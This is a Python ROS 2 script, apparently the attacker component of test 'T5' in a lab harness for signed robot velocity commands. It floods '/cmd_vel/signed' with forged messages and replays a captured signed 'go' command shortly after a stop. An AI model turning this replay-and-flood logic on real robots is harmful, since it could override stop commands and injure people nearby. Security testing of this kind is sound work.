"""T5 的攻擊者：只訂閱與發佈 /cmd_vel/signed，不讀私鑰。argv[1]: flood|noflood"""
import sys, time
import rclpy
from rclpy.serialization import serialize_message
from common import SignedTwist, qos, signed
flood = sys.argv[1] == 'flood'
rclpy.init(); n = rclpy.create_node('attacker')
pub = n.create_publisher(SignedTwist, '/cmd_vel/signed', qos(100))
st = {'go': None, 'mute': 0.0, 'send': None, 'at': 0.0}
def on(m):
    if m.signature[0:3].tolist() == [7, 7, 7]: return            # 自己的偽造訊息
    if m.command.linear.x > 0:
        if st['go'] is not None and m.sequence <= st['go'].sequence: return
        st['go'], st['mute'] = m, time.time() + 0.015             # 看到 go 後再灌 15 ms，然後停
    elif st['go'] is not None and m.sequence == st['go'].sequence + 1:
        st['send'], st['at'] = st['go'], time.time() + 0.03       # 看到 stop，30 ms 後補送 go
n.create_subscription(SignedTwist, '/cmd_vel/signed', on, qos())
bogus = serialize_message(signed(5, forge=True))                 # digest 正確、簽章錯誤
sent = 0
while rclpy.ok():
    now = time.time()
    if st['send'] and now >= st['at']:
        pub.publish(st['send']); st['send'] = None; st['mute'] = -(now + 0.05)
    m = st['mute']
    active = flood and (now < m if m > 0 else now > -m)
    if active:
        for _ in range(20): pub.publish(bogus)
        sent += 20
    try: rclpy.spin_once(n, timeout_sec=0.0 if active else 0.002)
    except (KeyboardInterrupt, rclpy.executors.ExternalShutdownException): break
